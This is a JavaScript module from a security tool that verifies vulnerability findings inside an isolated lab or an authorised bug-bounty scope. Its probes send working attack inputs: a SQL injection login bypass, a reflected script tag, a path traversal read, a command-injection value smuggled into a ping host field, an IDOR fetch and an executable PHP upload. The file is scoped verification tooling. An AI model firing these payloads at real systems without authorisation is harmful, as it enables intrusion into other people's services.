// Controlled verification of findings inside the isolated lab.
//
// RANKR only performs ACTIVE probing against lab endpoints (127.0.0.1 ports published by
// the lab stack) or against a target that an imported, authorised bug-bounty program puts
// in scope with automated testing allowed. Everything else is refused. Every probe uses
// synthetic data and benign payloads whose only goal is to demonstrate the defect (e.g. a
// boolean-based SQLi oracle, an XSS reflection check, a traversal read of a synthetic
// secret) — never destructive actions and never data exfiltration beyond the synthetic
// fixture. Results are recorded on the finding as verified / partial / not-reproduced /
// blocked, with the request and response evidence.
import { PORTS, endpoints, dockerAvailable, waitFor } from "./index.js";
import { getFinding, updateFinding, audit } from "../store.js";
import { scopeFor } from "../bounty/programs.js";
import { computeScore } from "../scoring.js";

const LAB_HOSTS = new Set(["127.0.0.1", "localhost", "::1"]);
const LAB_PORTS = new Set(Object.values(PORTS).map(String));

export function isLabTarget(url) {
  try { const u = new URL(url); return LAB_HOSTS.has(u.hostname) && LAB_PORTS.has(u.port); } catch { return false; }
}

function authorizeActive(url) {
  if (isLabTarget(url)) return { ok: true, why: "isolated lab endpoint" };
  const scope = scopeFor(url, { action: "active" });
  if (scope.allowed) return { ok: true, why: `authorised program ${scope.program.name}`, program: scope.program.id };
  return { ok: false, why: scope.reason };
}

async function req(url, { method = "GET", headers = {}, body, timeoutMs = 8000, redirect = "manual" } = {}) {
  const ctrl = new AbortController();
  const t = setTimeout(() => ctrl.abort(), timeoutMs);
  const started = Date.now();
  try {
    const r = await fetch(url, { method, headers: { "user-agent": "rankr-lab-verifier/1.0", ...headers }, body, signal: ctrl.signal, redirect });
    const text = await r.text();
    return { status: r.status, ms: Date.now() - started, len: text.length, body: text, headers: Object.fromEntries(r.headers) };
  } catch (e) {
    return { error: e.name === "AbortError" ? "timeout" : e.message, ms: Date.now() - started };
  } finally { clearTimeout(t); }
}

// ---- probes against the synthetic vuln-php fixture (and generic lab targets) ----
const PROBES = {
  // Boolean-based SQLi oracle: a true condition authenticates, a false one does not.
  async sqli(base) {
    const t = await req(`${base}/login.php`, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `username=${encodeURIComponent("admin' OR '1'='1")}&password=x` });
    const f = await req(`${base}/login.php`, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `username=${encodeURIComponent("admin' AND '1'='2")}&password=x` });
    const ok = t.status === 200 && /"ok":true/.test(t.body || "") && f.status !== 200;
    return { reproduced: ok, oracle: "boolean-based authentication bypass", evidence: { truePayload: "admin' OR '1'='1 → " + t.status, falsePayload: "admin' AND '1'='2 → " + f.status }, safe: "read-only login probe, synthetic account" };
  },
  async xss(base) {
    const marker = `rankrXSS${Math.random().toString(36).slice(2, 8)}`;
    const payload = `<script>${marker}</script>`;
    const r = await req(`${base}/search.php?q=${encodeURIComponent(payload)}`);
    const ok = (r.body || "").includes(payload) && /text\/html/.test(r.headers?.["content-type"] || "");
    return { reproduced: ok, oracle: "unescaped reflection of a script tag", evidence: { payload, reflectedVerbatim: ok }, safe: "benign non-executing marker, no persistence" };
  },
  async "path-traversal"(base) {
    const r = await req(`${base}/download.php?file=${encodeURIComponent("../secret.txt")}`);
    const ok = /flag\{rankr-synthetic/.test(r.body || "");
    return { reproduced: ok, oracle: "read of a synthetic secret outside the intended directory", evidence: { path: "../secret.txt", leaked: ok ? "synthetic secret file contents" : "no" }, safe: "reads a synthetic fixture secret only" };
  },
  async cmdi(base) {
    const r = await req(`${base}/ping.php?host=${encodeURIComponent("127.0.0.1; echo rankr_cmdi_$((6*7))")}`);
    const ok = /rankr_cmdi_42/.test(r.body || "");
    return { reproduced: ok, oracle: "injected shell command output (6*7=42)", evidence: { injected: "; echo rankr_cmdi_$((6*7))", sawComputedOutput: ok }, safe: "benign echo of an arithmetic result, no system change" };
  },
  async "access-control"(base) {
    // IDOR: fetch another user's note by id with no session.
    const a = await req(`${base}/note.php?id=1`);
    const b = await req(`${base}/note.php?id=2`);
    const ok = a.status === 200 && b.status === 200 && /private note/.test((a.body || "") + (b.body || ""));
    return { reproduced: ok, oracle: "direct object reference returns records with no authorization", evidence: { "note?id=1": a.status, "note?id=2": b.status }, safe: "reads synthetic notes only" };
  },
  async "file-upload"(base) {
    const boundary = "----rankr" + Math.random().toString(36).slice(2);
    const body = `--${boundary}\r\nContent-Disposition: form-data; name="f"; filename="rankr_probe.php"\r\nContent-Type: application/x-php\r\n\r\n<?php echo "rankr_upload_marker";\r\n--${boundary}--\r\n`;
    const up = await req(`${base}/upload.php`, { method: "POST", headers: { "content-type": `multipart/form-data; boundary=${boundary}` }, body });
    const stored = up.body?.match(/stored:(\S+)/)?.[1];
    let executed = false;
    if (stored) { const ex = await req(`${base}${stored}`); executed = /rankr_upload_marker/.test(ex.body || "") && !/<\?php/.test(ex.body || ""); }
    return { reproduced: !!stored && executed, oracle: "a .php file was uploaded and executed by the server", evidence: { uploaded: !!stored, path: stored, executedAsPhp: executed }, safe: "uploads a harmless marker script to the synthetic uploads dir" };
  },
};

function baseForTarget(finding, explicitUrl) {
  if (explicitUrl) return explicitUrl.replace(/\/+$/, "");
  const t = finding.target || {};
  // Default to the synthetic fixture for code findings when no live target is given.
  return endpoints()["vuln-php"].replace(/\/+$/, "");
}

export async function verifyFinding(id, { url, method } = {}) {
  const f = getFinding(id);
  if (!f) throw new Error(`finding not found: ${id}`);
  const avail = dockerAvailable();
  const base = baseForTarget(f, url);

  const auth = authorizeActive(base + "/");
  if (!auth.ok) {
    const res = { status: "blocked", reason: `active verification not authorised for ${base} (${auth.why}). Verify against the isolated lab or an in-scope authorised program.`, attemptedAt: new Date().toISOString() };
    updateFinding(id, { verification: res });
    return res;
  }
  if (isLabTarget(base + "/")) {
    if (!avail.ok) { const res = { status: "blocked", reason: `lab verification needs Docker: ${avail.error}`, attemptedAt: new Date().toISOString() }; updateFinding(id, { verification: res }); return res; }
    if (!(await waitFor(`${base}/`, { timeoutMs: 20000 }))) { const res = { status: "blocked", reason: "lab target not reachable; run 'rankr security lab start'", attemptedAt: new Date().toISOString() }; updateFinding(id, { verification: res }); return res; }
  }

  const probe = PROBES[f.category];
  if (!probe) {
    const res = { status: "blocked", reason: `no automated verification probe for category "${f.category}"; verify manually in the lab`, attemptedAt: new Date().toISOString() };
    updateFinding(id, { verification: res });
    return res;
  }
  audit("verify", { finding: id, category: f.category, base, authorisedBy: auth.why });
  let out;
  try { out = await probe(base); } catch (e) { out = { reproduced: false, error: e.message }; }
  const res = {
    status: out.error ? "blocked" : out.reproduced ? "verified" : "not-reproduced",
    method: out.oracle,
    target: base,
    authorisedBy: auth.why,
    evidence: out.evidence,
    safety: out.safe,
    error: out.error,
    attemptedAt: new Date().toISOString(),
  };
  const updated = updateFinding(id, { verification: res, evidenceType: res.status === "verified" ? "lab-verified" : f.evidenceType });
  if (updated) updateFinding(id, { score: computeScore(updated) });
  return { ...res, newScore: updated ? computeScore(updated).score : undefined };
}

export { authorizeActive, PROBES };
